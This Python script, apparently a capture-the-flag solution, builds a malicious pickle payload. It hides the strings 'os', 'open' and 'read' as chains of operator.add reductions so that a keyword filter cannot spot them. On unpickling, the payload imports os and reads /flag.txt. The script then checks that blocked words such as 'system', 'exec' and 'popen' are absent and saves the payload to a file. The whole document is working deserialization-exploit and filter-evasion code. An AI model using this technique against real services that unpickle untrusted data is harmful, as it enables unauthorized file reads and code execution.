import pickle, operator, importlib, builtins, pickletools


class _Add:
    """Forces pickle to reconstruct a+b via operator.add at unpickle time,
    instead of writing the literal concatenated string into the file."""

    def __init__(self, a, b):
        self.a, self.b = a, b

    def __reduce__(self):
        return (operator.add, (self.a, self.b))


def hide(s):
    """Turn a string into a chain of _Add objects so it never appears
    as contiguous bytes in the pickled output."""
    if len(s) < 2:
        return s
    acc = s[0]
    for ch in s[1:]:
        acc = _Add(acc, ch)
    return acc


class Call:
    """Represents func(*args), resolved lazily when pickle walks the graph."""

    def __init__(self, func, *args):
        self.func, self.args = func, args

    def __reduce__(self):
        return (operator.call, (self.func, *self.args))


FLAG_PATH = "/flag.txt"  # adjust once confirmed

os_module = Call(importlib.import_module, hide("os"))
open_func = Call(builtins.getattr, os_module, hide("open"))
fd = Call(open_func, FLAG_PATH, 0)
read_func = Call(builtins.getattr, os_module, hide("read"))
final = Call(read_func, fd, 4096)

payload = pickle.dumps(final, protocol=4)

# --- sanity checks before you upload ---
for bad in (b"os", b"system", b"subprocess", b"exec", b"eval", b"popen"):
    print(bad, "present:", bad in payload)

with open("payload_hidden.bin", "wb") as f:
    f.write(payload)

pickletools.dis(payload)  # eyeball the opcode stream yourself
